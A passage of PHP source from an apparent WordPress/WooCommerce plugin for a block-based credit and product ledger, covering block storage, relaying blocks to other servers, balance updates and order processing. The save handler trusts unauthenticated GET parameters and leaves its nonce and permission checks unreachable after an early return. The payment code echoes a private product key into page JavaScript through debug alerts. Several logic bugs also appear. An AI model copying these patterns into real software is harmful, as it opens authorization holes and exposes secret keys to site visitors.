						array_push( $user_map[$key], $block[$key] );
					}
				}
								
				$dir['map'] =  $map ;
				$user_dir['map'] = $user_map ;
				update_site_option(	$block['blockID'],  $block );
				
				if( $streamKey )
					update_site_option( $streamKey, $user_dir );
				
				update_site_option( "scriptbank_block_data", $dir );
								 
				//getting the site data where block references are stored
				$site_data = (array) get_site_option("scriptbank_site_data");
				$block_data = (array) $site_data[$block['blockID']];
								 
				if( $streamKey && ! in_array( $streamKey, $block_data ) )
					array_push( $block_data, $streamKey );
								 
				$site_data[$block['blockID']] = $block_data;
								 
				//set the site data back to the database
				update_site_option( "scriptbank_site_data", $site_data );
				//echo json_encode( array('recieved' => 'true', 'data' => $blockDatas, 'saved' => true ) );
								 
				//getting data for each table;
				$tables 		= array(
					'scriptBudgets',
					'scriptExchanges',
					'productStore',
					'scriptAgreements',
					'scriptAdvert'
				);
				$budgetTrans = array(
					"CREATEBUDGET",
					"UPDATEBUDGET",
					"ADDITEM", 
					"UPDATEITEM", 
					"CANCELITEM", 
					"SUGGESTITEM",
					"SUGGESTBUDGET", 
					"BUSINESS", 
					"EXECUTEBUDGET"
				);
				
				$productTrans = array(
					"CREATEPRODUCT", 
					"BUYPRODUCT", 
					"PRODUCTSUB", 
					"UPDATEPRODUCT", 
					"REMOVEPRODUCT", 
					"PROFITSHARING", 
					"PROFITRECIEVE"
				);
				//looping through all the tables.
				if( in_array( $block['transType'], $budgetTrans ) && is_array( $block['agreement']) ){
					$budgetStore = (array) get_site_option( 'scriptBudgets' );
					$map  		= (array) $budgetStore["map"];
					$keys 		= array_keys( $block['agreement'] );
										
					//first hand update the block into the database
					update_site_option( $block['agreement']['budgetID'],$block['agreement'] );
					
					if(! $map['budgetID'] )
						$map['budgetID'] = array();
					
					$update = true;
					$index 	= false;
					if( in_array($block['agreement']['budgetID'], $map['budgetID'] ) ){
						$index = array_search( $block['agreement']['budgetID'], $map['budgetID'] );
						
						if( is_int($index)){
							$block_id = $map['blockID'][$index];
							$check 		= get_site_option( $block_id );
							
							if( $check && $check['transTime'] > $block['transTime'] )
								$update = false;
						}
						
					}
										
					foreach( $keys as $key ){
						
						if( ! $update ) continue;
						
						if( ! $map[$key] )
							$map[$key] = array();
											
						if( gettype($block['agreement'][$key]) != "array" ){
							if( is_int($index) ){
								$map[$key][$index] = $block['agreement'][$key];
							} else {
								array_push( $map[$key], $block['agreement'][$key] );
							}
						} elseif( $key == 'agreement' && is_array($block['agreement'][$key]) ){
							$ag_block 	= $block['agreement'][$key];
							$agreeID 	= $ag_block['agreeID'];
							$agreeStore = (array) get_site_option( 'scriptAgreements' );
							$ag_map  		= (array) $agreeStore["map"];
							$ag_keys 		= array_keys( $ag_block );
							
							$indexa 	= false;
							
							if(! $ag_map['agreeID'] )
								$ag_map['agreeID'] = array();

							if( in_array($agreeID, $ag_map['agreeID'] ) ){
								$indexa = array_search( $agreeID, $ag_map['agreeID'] );
							} 
							
							foreach( $ag_keys as $akey ){
								if( gettype($ag_block[$akey]) != "array" ){
									if( ! $ag_map[$akey] )
										$ag_map[$akey] = array();
									
									
									if( $indexa ){
										$ag_map[$akey][$indexa] = $ag_block[$akey];
									} else {
										array_push( $ag_map[$akey], $ag_block[$akey] );
									}									
								}
							}
												
							$agreeStore["map"] = $ag_map;
							update_site_option( 'scriptAgreements', $agreeStore );
												
							//save the Agreement
							update_site_option( $agreeID, $ag_block );
							array_push( $map[$key], $agreeID );
						}
					}
					
					if( ! $map['blockID'] )
						$map['blockID']		= array();
					
					if( $update ){
						if( is_int( $index) ){
							$map['blockID'][$index] = $block['blockID'];
						} else {
							array_push( $map['blockID'], $block['blockID'] );
						}
					}
										
					$budgetStore["map"]  = $map;
										
					//save the table 
					update_site_option( 'scriptBudgets', $budgetStore );
				} else if( in_array( $block['transType'], $productTrans ) && is_array( $block['agreement'] ) &&  $block['agreement']['productID'] ) {
					$productStore = (array) get_site_option( 'productStore' );
					$map  		= (array) $productStore["map"];
					$keys 		= array_keys( $block['agreement'] );
										
					//first hand update the block into the database
					update_site_option( $block['agreement']['productID'],$block['agreement'] );

					if(! $map['productID'] )
						$map['productID'] = array();
					
					$index 	= false;
					$update = true;

					if( in_array($block['agreement']['productID'], $map['productID'] ) ){
						$index = array_search( $block['agreement']['productID'], $map['productID'] );
						
						if( is_int($index)){
							$block_id = $map['blockID'][$index];
							$check 		= get_site_option( $block_id );
							
							if( $check && $check['transTime'] > $block['transTime'] )
								$update = false;
						}
						
					} 
										
					foreach( $keys as $key ){
						
						if( ! $update ) continue;
						
						if( ! $map[$key] )
							$map[$key] = array();
											
						if( gettype($block['agreement'][$key]) != "array" ){		
							if( is_int($index) ){
								$map[$key][$index] = $block['agreement'][$key];
							} else {
								array_push( $map[$key], $block['agreement'][$key] );
							}
						} elseif( $key == 'agreement' && is_array($block['agreement'][$key]) ){
							$ag_block 	= $block['agreement'][$key];
							$agreeID 	= $ag_block['agreeID'];
							$agreeStore = (array) get_site_option( 'scriptAgreements' );
							$ag_map  		= (array) $agreeStore["map"];
							$ag_keys 		= array_keys( $ag_block );
							if(! $ag_map['agreeID'] )
								$ag_map['agreeID'] = array();
							$indexa 	= false;
							if( in_array($agreeID, $ag_map['agreeID'] ) ){
								$indexa = array_search( $agreeID, $ag_map['agreeID'] );
							} 
							
							foreach( $ag_keys as $akey ){
								if( gettype($ag_block[$akey]) != "array" ){
									if( ! $ag_map[$akey] )
										$ag_map[$akey] = array();
									
									
									if( is_int($indexa) ){
										$ag_map[$akey][$indexa] = $ag_block[$akey];
									} else {
										array_push( $ag_map[$akey], $ag_block[$akey] );
									}									
								}
							}
												
							$agreeStore["map"] = $ag_map;
							update_site_option( 'scriptAgreements', $agreeStore );
												
							//save the Agreement
							update_site_option( $agreeID, $ag_block );
							array_push( $map[$key], $agreeID );
						}
					}
					
					if( ! $map['blockID'] )
						$map['blockID']		= array();
					
					if( $update ){
						if( is_int($index) ){
							$map['blockID'][$index] = $block['blockID'];
						} else {
							array_push( $map['blockID'], $block['blockID'] );
						}
					}
										
					$productStore["map"]  = $map;
										
					//save the table 
					update_site_option( 'productStore', $productStore );
				} else if( ( $block['transType'] == "CREATEADVERT" || $block['transType'] == "UPDATEADVERT" || $block['transType'] == "ADVERT" || $block['transType'] == "ADVERTPAY" ) && is_array( $block['agreement'] ) &&  $block['agreement']['advertID'] ) {
					$adsStore 	= (array) get_site_option( 'scriptAdvert' );
					$map  		= (array) $adsStore["map"];
					$keys 		= array_keys( $block['agreement'] );

					$this->add_bsa_advert($block['agreement']);
										
					//first hand update the block into the database
					update_site_option( $block['agreement']['advertID'],$block['agreement'] );

					if(! $map['advertID'] )
						$map['advertID'] = array();

					$index 	= false;
					$update = true;
					if( in_array($block['agreement']['advertID'], $map['advertID'] ) ){
						$index = array_search( $block['agreement']['advertID'], $map['advertID'] );
						
						if( is_int($index)){
							$block_id = $map['blockID'][$index];
							$check 		= get_site_option( $block_id );
							
							if( $check && $check['transTime'] > $block['transTime'] )
								$update = false;
						}
					}
										
					foreach( $keys as $key ){
						
						if( ! $update ) continue;
						
						if( ! $map[$key] )
							$map[$key] = array();
											
						if( gettype($block['agreement'][$key]) != "array" ){		
							if( $index ){
								$map[$key][$index] = $block['agreement'][$key];
							} else {
								array_push( $map[$key], $block['agreement'][$key] );
							}
						} elseif( $key == "agreement" && is_array($block['agreement'][$key]) ){
							$ag_block 	= $block['agreement'][$key];
							$agreeID 	= $ag_block['agreeID'];
							$agreeStore = (array) get_site_option( 'scriptAgreements' );
							$ag_map  		= (array) $agreeStore["map"];
							$ag_keys 		= array_keys( $ag_block );
							if(! $ag_map['agreeID'] )
								$ag_map['agreeID'] = array();
							
							$indexa 	= false;
							if( in_array($agreeID, $ag_map['agreeID'] ) ){
								$indexa = array_search( $agreeID, $ag_map['agreeID'] );
							}
							
							foreach( $ag_keys as $akey ){
								if( gettype($ag_block[$akey]) != "array" ){
									if( ! $ag_map[$akey] )
										$ag_map[$akey] = array();
									
									
									if( is_int($indexa) ){
										$ag_map[$akey][$indexa] = $ag_block[$akey];
									} else {
										array_push( $ag_map[$akey], $ag_block[$akey] );
									}									
								}
							}
												
							$agreeStore["map"] = $ag_map;
							update_site_option( 'scriptAgreements', $agreeStore );
												
							//save the Agreement
							update_site_option( $agreeID, $ag_block );
							array_push( $map[$key], $agreeID );
						}
					}
					if( ! $map['blockID'] )
						$map['blockID']		= array();
					
					if( $update ){
						if( is_int($index) ){
							$map['blockID'][$index] = $block['blockID'];
						} else {
							array_push( $map['blockID'], $block['blockID'] );
						}
					}
										
					$adsStore["map"]  = $map;
										
					//save the table 
					update_site_option( 'scriptAdvert', $adsStore );
				}
				else if( ( $block['transType'] == "CREDIT" || $block['transType'] == "GETCREDIT" ) && $block['agreement'] && gettype( $block['agreement'] ) == "array" && $block['agreement']['agreeType'] == "PRODUCT" && $block['agreement']['storeID'] ){
					$storeID 	= $block['agreement']['storeID'];
					$store 		= (array) get_site_option( $storeID );
									
					if( ! $store['products'] )
						$store['products'] 	= array();
									 
					$products 	= array_keys( $store['products'] );
					$product_name = str_replace( ' ', '_', $block['agreement']['name'] );
									 
					if( ! in_array( $product_name, $products ))
						$store['products'][$product_name ] = array();
									 
					if( ! $store['products'][$product_name]['users'] )
						$store['products'][$product_name]['users'] = array(); 
									 
					if( $block['transType'] == "GETCREDIT" ){
						array_push( $store['products'][$product_name ]['users'], $block['blockID'] );
					} else {
						$store['products'][$product_name ]['product_info']	= $block['agreement'];
					}
									 
					if( ! $store['users'] )
						$store['users'] = array();
									 
						$user = array(
							'transTime' => $block['transTime'],
							'blockID'	=> $block['blockID'],
							'blockKey'	=> $block['blockKey']
						);
									 
					array_push( $store['users'], $user );
									 
									 
					update_site_option( $storeID, $store );
				}

				if( is_array( $block['agreement'] ) && $block['agreement']['agreeID'] ){
					$ag_block 	= $block['agreement'];
					$agreeID 	= $ag_block['agreeID'];
					$agreeStore = (array) get_site_option( 'scriptAgreements' );
					$ag_map  		= (array) $agreeStore["map"];
					$ag_keys 		= array_keys( $ag_block );
					if(! $ag_map['agreeID'] )
						$ag_map['agreeID'] = array();

					if( in_array($agreeID, $ag_map['agreeID'] ) ){
						$indexa = array_search( $agreeID, $ag_map['agreeID'] );
					} else {
						$indexa 	= false;
					}
					
					foreach( $ag_keys as $akey ){
						if( gettype($ag_block[$akey]) != "array" ){
							if( ! $ag_map[$akey] )
								$ag_map[$akey] = array();
							
							
							if( $indexa ){
								$ag_map[$akey][$indexa] = $ag_block[$akey];
							} else {
								array_push( $ag_map[$akey], $ag_block[$akey] );
							}									
						}
					}
					
					/* if( ! $ag_map['blockID'] )
						$ag_map['blockID']		= array();
					
					array_push( $ag_map['blockID'], $block['blockID'] ); */
					
					//$ag_map['blockID'] 	= $block['blockID'];//making it queriable
												
					$agreeStore["map"] = $ag_map;
					update_site_option( 'scriptAgreements', $agreeStore );
												
					//save the Agreement
					update_site_option( $agreeID, $ag_block );
					array_push( $map[$key], $agreeID );
				}
								
				/* if( is_array( $block['agreements'] ) ){
					$agreements = (array) $block['agreements'];
									
					foreach( $agreements as $agreement ){
						$ag_block 	= $agreement;
						$agreeID 	= $ag_block['agreeID'];
						$agreeStore = (array) get_site_option( 'scriptAgreements' );
						$ag_map  		= (array) $agreeStore["map"];
						$ag_keys 		= array_keys( $ag_block );
						foreach( $ag_keys as $akey ){
							if( gettype($ag_block[$akey]) != "array" ){
								if( ! $ag_map[$akey] )
									$ag_map[$akey] = array();
													
								array_push( $ag_map[$akey], $ag_block[$akey] );
							}
						}
													
						$agreeStore["map"] = $ag_map;
						update_site_option( 'scriptAgreements', $agreeStore );
													
						//save the Agreement
						update_site_option( $agreeID, $ag_block );
						array_push( $map[$key], $agreeID );
					}
				} *///agreements handler now hold block ids alone 
								
				if( is_array( $block['exchangeNote'] ) && $block['exchangeNote']['exchangeID'] ){
					$ex_block 		= $block['exchangeNote'];
					$exchangeID 	= $ex_block['exchangeID'];
					$exStore 		= (array) get_site_option( 'scriptExchanges' );
					$ag_map  		= (array) $exStore["map"];
					$ag_keys 		= array_keys( $ex_block );
					
					if(! $ag_map['exchangeID'] )
						$ag_map['exchangeID'] = array();
					
					$update = true;
					$index 	= false;
					if( in_array($exchangeID, $ag_map['exchangeID'] ) ){
						$index = array_search( $exchangeID, $ag_map['exchangeID'] );
						
						if( is_int($index)){
							$block_id = $ag_map['blockID'][$index];
							$check 		= get_site_option( $block_id );
							
							if( $check && $check['transTime'] > $block['transTime'] )
								$update = false;
						}
					}
					
					foreach( $ag_keys as $akey ){
						
						if( ! $update ) continue;
						
						if( gettype($ex_block[$akey]) != "array" ){
							if( ! $ag_map[$akey] )
								$ag_map[$akey] = array();
							
							if( is_int($index) ){
								$ag_map[$akey][$index] = $ex_block[$akey];
							} else {
								array_push( $ag_map[$akey],  $ex_block[$akey] );
							}
						}
					}
					
					if( ! $ag_map['blockID'] )
						$ag_map['blockID']		= array();
					
					if( $update ){
						if( is_int($index) ){
							$ag_map['blockID'][$index] = $block['blockID'];
						} else {
							array_push( $ag_map['blockID'], $block['blockID'] );
						}
					}
												
					$exStore["map"] = $ag_map;
					update_site_option( 'scriptExchanges', $exStore );
												
					//save the Agreement
					update_site_option( $exchangeID, $ex_block );
					//array_push( $map[$key], $agreeID );
				}
				if( is_array( $block['productNote'] ) && $block['productNote']['exchangeID'] ){
					$ex_block 		= $block['productNote'];
					$exchangeID 	= $ag_block['exchangeID'];
					$exStore 		= (array) get_site_option( 'scriptExchanges' );
					$ag_map  		= (array) $exStore["map"];
					$ag_keys 		= array_keys( $ex_block );
					
					if(! $ag_map['exchangeID'] )
						$ag_map['exchangeID'] = array();

					$update = true;
					$index 	= false;
					if( in_array($exchangeID, $ag_map['exchangeID'] ) ){
						$index = array_search( $exchangeID, $ag_map['exchangeID'] );
						
						if( is_int($index)){
							$block_id = $ag_map['blockID'][$index];
							$check 		= get_site_option( $block_id );
							
							if( $check && $check['transTime'] > $block['transTime'] )
								$update = false;
						}
					}
					
					foreach( $ag_keys as $akey ){
						if( ! $update ) continue;
						if( gettype($ex_block[$akey]) != "array" ){//any array based data could be gotten directly from the block
							if( ! $ag_map[$akey] )
								$ag_map[$akey] = array();
												
							if( is_int($index) ){
								$ag_map[$akey][$index] = $ex_block[$akey];
							} else {
								array_push( $ag_map[$akey],  $ex_block[$akey] );
							}
						}
					}
					
					if( $update ){
						if( is_int($index) ){
							$ag_map['blockID'][$index] = $block['blockID'];
						} else {
							array_push( $ag_map['blockID'], $block['blockID'] );
						}
					}
												
					$exStore["map"] = $ag_map;
					update_site_option( 'scriptExchanges', $exStore );
												
					//save the Agreement
					update_site_option( $exchangeID, $ex_block );
					//array_push( $map[$key], $agreeID );
				}
				
				$this->verify_block();
				$this->share_block();
				return true;				
								
			} 
					
			/* $table 				= $wpdb->prefix . 'scriptTransactions';
			$agreeTable 		= $wpdb->prefix . 'scriptAgreements';
			$budgetTable 		= $wpdb->prefix . 'scriptBudgets';
			
			if( $this->current_block['exchangeNote'] ){
				$exchangeNote 		= $this->current_block['exchangeNote'];
				$this->current_block['exchangeNote']  = $exchangeNote['exchangeID'];
				$exTable 			= $wpdb->prefix . 'scriptExchanges';
				$this->save_table( $exTable, $exchangeNote, 'exchangeID' );				
				
				$wpdb->insert( $exTable, $exchangeNote );
			}			
			
			if( $this->current_block['agreement'] ){
				
				if( ! empty( $this->current_block['productID'] ) && is_array( $this->current_block['agreement'] ) ){
					$productTable 	= $wpdb->prefix . 'productStore';
					$productInfo = $this->current_block['agreement'];
					if( ! array_key_exists( 'name', $productInfo ) || ! array_key_exists( 'value', $productInfo ) || ! array_key_exists( 'description', $productInfo ) ){
						if( array_key_exists('agreeID', $productInfo) ){
							$this->save_table( $agreeTable, $productInfo, 'agreeID' );
							$wpdb->insert( $agreeTable, $productInfo );
							$this->current_block['agreement'] = $productInfo['agreeID'];
						}
						else if( array_key_exists('budgetID', $productInfo)  ){
							
							if( is_array( $productInfo['budgetItems'] ) )
								$productInfo['budgetItems'] = serialize($productInfo['budgetItems']);
							
							$this->save_table( $budgetTable, $productInfo, 'budgetID' );
							$wpdb->insert( $budgetTable, $productInfo );
							$this->current_block['agreement'] = $productInfo['budgetID'];
						}
					}
					else {
						$this->save_table( $productTable, $productInfo, 'productID' );
						$wpdb->insert( $productTable, $productInfo );
						$this->current_block['agreement'] = $productInfo['productID'];
					}
				}
				else if( ! empty( $this->current_block['budgetID'] ) && is_array( $this->current_block['agreement'] ) ){
					$budgetTable 	= $wpdb->prefix . 'scriptBudgets';
					$productInfo = $this->current_block['agreement'];
					if( ! array_key_exists( 'recursion', $productInfo ) || ! array_key_exists( 'budgetDesc', $productInfo ) || ! array_key_exists( 'budgetID', $productInfo ) ){
						if( array_key_exists('agreeID', $productInfo) ){
							$this->save_table( $agreeTable, $productInfo, 'agreeID' );
							$wpdb->insert( $agreeTable, $productInfo );
							$this->current_block['agreement'] = $productInfo['agreeID'];
						}
					}
					else {
						if( is_array( $productInfo['budgetItems'] ) )
							$productInfo['budgetItems'] = serialize($productInfo['budgetItems']);
						$this->save_table( $budgetTable, $productInfo, 'budgetID' );
						$wpdb->insert( $budgetTable, $productInfo );
						$this->current_block['agreement'] = $productInfo['budgetID'];
					}
					
				}
				else if( is_array( $this->current_block['agreement'] ) && array_key_exists('agreeID', $this->current_block['agreement'] ) ){
					$this->save_table( $agreeTable, $productInfo, 'agreeID' );
					$wpdb->insert( $agreeTable, $this->current_block['agreement'] );
					$this->current_block['agreement'] = $productInfo['agreeID'];
				}
			}
			
			if( $this->current_block['agreements'] && count( $this->current_block['agreements'] ) > 0 ){
				foreach( $this->current_block['agreements'] as $key => $agreement ){
					$this->save_table( $agreeTable, $agreement, 'agreeID' );
					$wpdb->insert( $agreeTable, $agreement );
					$this->current_block['agreements'][ $key ] = $agreement['agreeID'];
				}
			}
			
			$this->save_table( $table, $this->current_block, 'blockID' );
			
			/* if( ! get_site_transient( $this->current_block['blockID'] ) ) {
				set_site_transient( $this->current_block['blockID'], serialize( $this->current_block ) );
				echo "Set " . $this->current_block['blockID'];
			} */
			/*
			$insert = $wpdb->insert( $table, $this->current_block );
			
			$this->verify_block();
			$this->share_block();
			
			if( $insert )
				return $wpdb->insert_id;
			
			else 			
				return false; */
						
		}
		
		public function save_table( $table, $array, $key ){
			$tables 			= unserialize( get_site_option( $table ) );
			$update   			= false;
			$index 				= 0;
						
			if( ! is_array( $tables ) )
				$tables 			= array();
					
			if( ! is_array( $tables[ $key ] ) )
				$tables[ $key ] 	= array();
						
			if( in_array( $array[$key], $tables[ $key ] ) ){
				$update = true;
				$index 	= array_keys( $tables[ $key ], $array[$key] )[0];
			}			
			
			array_push( $tables[ $key ], $array[$key] );

			//var_dump( $array );
					
			 if( $array && count( $array ) ){			
				foreach( $array as $exKey => $exData ){
					$exKeys 		= $tables[ $exKey ];
					
					if( $exKey == $key ) continue;
								
					if( ! is_array( $exKeys ) )
						$exKeys 		= array();
					
					if( $update )
						$exKeys[ $index ] = $exData;
					
					else
						array_push( $exKeys, $exData );
								
					$tables[ $exKey ] 		= $exKeys;
				}
				
				update_site_option( $table, serialize( $tables ) );
			 }
					
		}
		
		public function chunk_data( $data, $len = 50 ){
			$string = chunk_split( $data, $len, "..." );
			$array 	= explode( $string, "..." );
			return $array;
		}
		
		public function share_block(){
			if( ! $this->current_block ) return;
			
			$block 		= $this->current_block;
					
			//can't share blocks to itself.
			//if( $block['noteServer'] == $_SERVER['SERVER_NAME'] ) return;
			$limit 		= 12;					
			$streamKey 	= $block['blockKey'];
			//$url 		= add_query_arg( 'blockData', $blockData, $this->current_block['noteServer'] );					
			
			$servers 		= (array) get_site_option("scriptbank_servers");
			
			foreach( $servers as $server ){
				
				if( ! $limit ) break;
				
				$limit--;
				/* $repData 	= $block['recipient'];
				$agreement 	= $block['agreement'];
				$exNote 	= $block['exchangeNote'];
				$agreements = $block['agreements']; */
				
				//unset( $block['recipient'], $block['agreement'], $block['exchangeNote'], $block['agreements'] );
				$array 	= $this->chunk_data( base64_encode( json_encode( $block ) ) );
				
				for( $x = 0, $y = 0; $x < count( $array); $x++ ){
					$data 	= $array[$x];
					$get 	=  wp_remote_post( $server, array(
							'method'		=> 'post',
							'body'			=> array(
								'blockData'		=>  $data,
								'streamKey'		=> $streamKey,
								'num' 			=> $x
						)
					) );
					
					if( is_wp_error( $get ) && $y < 10 ){
						$y++;
						$x--;
					} elseif( is_wp_error( $get ) && $y >= 10 ){
						break;
					}
					elseif( ! is_wp_error( $get ) ){
						$y = 0;
						$body 	= (array) @json_decode( wp_remote_retrieve_body( $get ), true );

						if( $body['num'] ){
							$x = intval( $body['num']);
							
							if( ! is_int( $x ) )
								$x = 0;
							
						}
					}
				}

				$get 	=  wp_remote_post( $server, array(
						'method'		=> 'post',
						'body'			=> array(
							'blockData'		=>  'STOP',
							'streamKey'		=> $streamKey
					)
				) );
								
			}
		}

		public function verify_block(){
			
			global $wpdb;
					
			if( ! $this->current_block ) return false;
			
			$block 		= $this->current_block;
					
			$blockID = $block['formerBlockID'];
					
			$query	= "SELECT * FROM {$wpdb->prefix}scriptTransactions WHERE blockID = %s";
					
			$formerBlock = $this->get_block( $blockID );
					
			if( $formerBlock  ) {
				$key = 'current_block_id';
				$query = "SELECT user_id FROM {$wpdb->prefix}usermeta WHERE meta_key = %s AND meta_value = %s";
				$userID = $wpdb->get_var( $wpdb->prepare( $query, array( $key, $formerBlock['blockID'] ) ) );
				
				if( ! isset( $userID ) )
					exit;
					
				if( isset( $userID ) ) {
					update_user_meta( $userID, $key, $block['blockID'] );
					//getting Mycred, since we can find a user.
					$type = $block['noteType'];
					
							
					if( $block['transType'] == 'SEND' && $type == "SBCRD" ){
						//comunicate with mycred now
						$value = get_user_meta( $userID, "scriptbank_balance", true );
						
						if( ! $value )
							$value = 0;
						
						$value 		-= (float) $block['transValue'];
						
						update_user_meta( $userID, "scriptbank_balance", $value );
					}
					else if( $block['transType'] == 'RECIEVE' && "SBCRD" == $type ){
						//comunicate with mycred now
						$value = get_user_meta( $userID, "scriptbank_balance", true );
						
						if( ! $value )
							$value = 0;
						
						$value 		+= (int) $block['transValue'];
						
						update_user_meta( $userID, "scriptbank_balance", $value );
					}
					else if( $block['transType'] == 'SEND' && $type != "SBCRD" ){
						//comunicate with mycred now
						$value = get_user_meta( $userID, "scriptbank_balance", true );
						
						if( ! $value )
							$value = 0;
						
						$value 		-= (int) $block['transValue'];
						
						update_user_meta( $userID, $type, $value );
					}
					else if( $block['transType'] == 'RECIEVE' && "SBCRD" != $type ){
						//comunicate with mycred now
						$value = get_user_meta( $userID, "scriptbank_balance", true );
						
						if( ! $value )
							$value = 0;
						
						$value 		+= (int) $block['transValue'];
						
						update_user_meta( $userID, $type, $value );
					}
				}
			}
					
		}
		 
		public function post_exists( $post_title ){
			global $wpdb;
						
			$query = "SELECT * FROM {$wpdb->prefix}posts WHERE post_title = '%s'";
			$result = $wpdb->get_row( $wpdb->prepare( $query, $post_title ) );
			
			if( $result != null )
				return true;
			
			else 
				return false;
		}
		
		/**
		 * Save the meta when the post is saved.
		 *
		 * @param int $post_id The ID of the post being saved.
		 */
		public function save( $post_id ) {
			
			global $wpdb;

			/*
			 * We need to verify this came from the our screen and with proper authorization,
			 * because save_post can be triggered at other times.
			 */
			 
			 
			 $post 	= get_post( $post_id );
			 
			 if( $post->post_type != 'product' ) return $post_id;
			 
			 $scriptbankKey 	= get_post_meta( $post_id, 'scriptbank_key', true );
			 
			 if( ( ! $scriptbankKey && isset( $_GET['productKey'] ) ) || ( isset( $_GET['productKey'] ) && $scriptbankKey && $_GET['productKey'] != $scriptbankKey  )  ) {
				 $scriptbankKey 	= $_GET['productKey'];
				 update_post_meta( $post_id, 'scriptbank_key', $scriptbankKey );
			 }
			 
			 $product 	= wc_get_product( $post_id );
			 $budget	= get_site_option("scriptbank_site_budget");
			 
			 if( isset( $_GET['sellersID'] ) ){
				$storeNote = get_user_meta( (int) $_GET['sellersID'], 'current_scriptbank_note', true );
				$storeKey	= get_user_meta( (int) $_GET['sellersID'], 'current_scriptbank_key', true );
				update_post_meta( $post_id, 'scriptbank_sellers_id', (int) $_GET['sellersID'] );
			}
			
			else if( ! $budget ||  empty( $budget['budgetNote'] ) ) {
				 
				 $storeNote = get_user_meta( $post->post_author, 'current_scriptbank_note', true );
				 $storeKey	= get_user_meta( $post->post_author, 'current_scriptbank_key', true );
				 update_post_meta( $post_id, 'scriptbank_sellers_id', $post->post_author );
			 }
			 else {
				 update_post_meta( $post_id, 'scriptbank_sellers_id', $post->post_author );
				 $storeNote = $budget['budgetNote'];
				 $user_id 	= get_current_user_id();
				 
				 if( $user_id ){
					 $storeNote = get_user_meta( $user_id, 'current_scriptbank_note', true );
					$storeKey	= get_user_meta( $user_id, 'current_scriptbank_key', true );
				 }
				 else {
					$storeNote = get_user_meta( $post->post_author, 'current_scriptbank_note', true );
					$storeKey	= get_user_meta( $post->post_author, 'current_scriptbank_key', true );
				 }
			 }
			 $value		= $product->get_price();
			$name 		= $product->get_name();
			$units		= $product->get_stock_quantity();
			$images		= array();
						
			//first get the featured images
			$post 		= get_post( (int) $product->get_image_id() );
			
			if( $post )
				array_push( $images, $post->guid );
						
			$product_images = $product->get_gallery_image_ids();
						
			foreach( $product_images as $image_id ){
				$post = get_post( (int) $image_id );
				array_push( $images, $post->guid );
			}
			
			update_post_meta( $post_id, 'Scriptbill_product_images', implode(',', $images) );
			
			
			
			
			return $post_id;
			// Check if our nonce is set.
			if ( ! isset( $_GET['scriptbank_inner_custom_box_nonce'] ) ) {
				return $post_id;
			}

			$nonce = $_GET['scriptbank_inner_custom_box_nonce'];

			// Verify that the nonce is valid.
			if ( ! wp_verify_nonce( $nonce, 'scriptbank_inner_custom_box' ) ) {
				return $post_id;
			}

			/*
			 * If this is an autosave, our form has not been submitted,
			 * so we don't want to do anything.
			 */
			if ( defined( 'DOING_AUTOSAVE' ) && DOING_AUTOSAVE ) {
				return $post_id;
			}

			// Check the user's permissions.
			if ( ! current_user_can( 'edit_post', $post_id ) ) {
				return $post_id;
			}

			/* OK, it's safe for us to save the data now. */

			// Sanitize the user input.
			$mydata = sanitize_text_field( $_GET['myplugin_new_field'] );

			// Update the meta field.
			update_post_meta( $post_id, '_my_meta_value_key', $mydata );
		}
		
		public function process_woocommerce_payment( $order_id ){
			global $wpdb;
			
			if( ! class_exists( "WC_Order" ) ) return;
			
			$order 			= new WC_Order( $order_id );
			$payment_method = $order->get_payment_method();
			$budgetPref 	= get_site_option("scriptbank_site_budget");
			$noteAddress 	= $budgetPref['budgetNote'];
			$storeOwner		= $budgetPref['budgetCreator'];
			$storeNote 		= get_user_meta( $storeOwner->ID, 'current_scriptbank_note', true );
			$storeKey 		= get_user_meta( $storeOwner->ID, 'current_scriptbank_key', true );
			
			//var_dump( $order );
			$currency = $order->get_currency();		
						
			$exists = $this->credit_exists( $currency );
			$items  = $order->get_items('line_item');
				
			foreach( $items as $item ):
				
				//to settle the payment, we have to create the product into Scripbill
				//database if the product does not exist before.
				$product     = $item->get_product();
					
				if( $product ) {
					$privKey 	= get_post_meta( $product->get_id(), 'scriptbank_key', true );
					$value		= $product->get_price();
					$name 		= $product->get_name();
					$units		= $product->get_stock_quantity();
					$description	= $product->description;
					if( empty( $units ) || ! is_numeric( $units ) ){
						$units = 1;
					}
					$images		= array();
						
					//first get the featured images
					$post 		= get_post( (int) $product->get_image_id() );
					array_push( $images, $post->guid );
						
					$product_images = $product->get_gallery_image_ids();
						
					foreach( $product_images as $image_id ){
						$post = get_post( (int) $image_id );
						array_push( $images, $post->guid );
					}
						
					if( empty( $privKey ) || ! $privKey ) {
						$privKey = wp_generate_password(30);
						update_post_meta( $product->get_id(), 'scriptbank_key', $privKey );
					}
						
					if( ! $exists ){
						$exists = "SBCRD";
					}
						
					$sellerID 	= get_post_meta( $product->get_id(), 'scriptbank_sellers_id', true );
						
					if( $sellerID ){
						$storeNote = get_user_meta( $sellerID, 'current_scriptbank_note', true );
						$storeKey = get_user_meta( $sellerID, 'current_scriptbank_key', true );
					}
					else {
						$post 	= get_post( $product->get_id() );
						
						if( $post ){
							$sellerID = $post->post_author;
							$storeNote = get_user_meta( $sellerID, 'current_scriptbank_note', true );
							$storeKey = get_user_meta( $sellerID, 'current_scriptbank_key', true );
						}
					}
					?>
					<script type="text/javascript">
						//try to derive the product ID from the private key we
						//generate for the product.
						alert("Present " + '<?php echo $privKey; ?>');
						function processTransaction( productBlock = null ){
							
							if( productBlock == null || ! productBlock.productID ) return;
							
							let productID = productBlock.productID;
							
							let body 	= document.querySelector('body');
							let divvy = document.createElement("div");
							divvy.setAttribute("class", "script-modal");
							let divvy2 = divvy.cloneNode();
							divvy2.setAttribute( "class", "script-modal-content script-padding script-border script-border-red" );
							let p = document.createElement("p");
							p.setAttribute("class", "script-text script-large script-orange");
							p.innerText	= "Please Wait While Transaction is Processing. Don't Close This Window Until Transaction Is Indicated To Be Finished!!";
							let value 		=  <?php echo $value; ?>;
							let currency 	=  '<?php echo $currency; ?>';
							let noteType 	= JSON.parse( sessionStorage.currentNote ).noteType;
							alert("value: " + value + " currency: " + currency + " note type: " + noteType );
								/* if( currency != noteType ){
									value 		= value * await Scriptbill.getExchangeValue( currency, noteType )[1];
								} */
							divvy2.appendChild( p );
							divvy.appendChild( divvy2 );
							body.appendChild( divvy );
							divvy.style.display = 'block';
							setTimeout(function(){
								alert("Buying Product, Product ID found: " + productID + " and Value: " + value );
								Scriptbill.buy_product( productID, value ).then( block =>{
									setTimeout(function(){
										if( block && ( block.transType == "BUYPRODUCT" || block.transType == "PRODUCTSUB" ) ){
											divvy2.setAttribute( "class", "script-modal-content script-padding script-border script-border-green" );
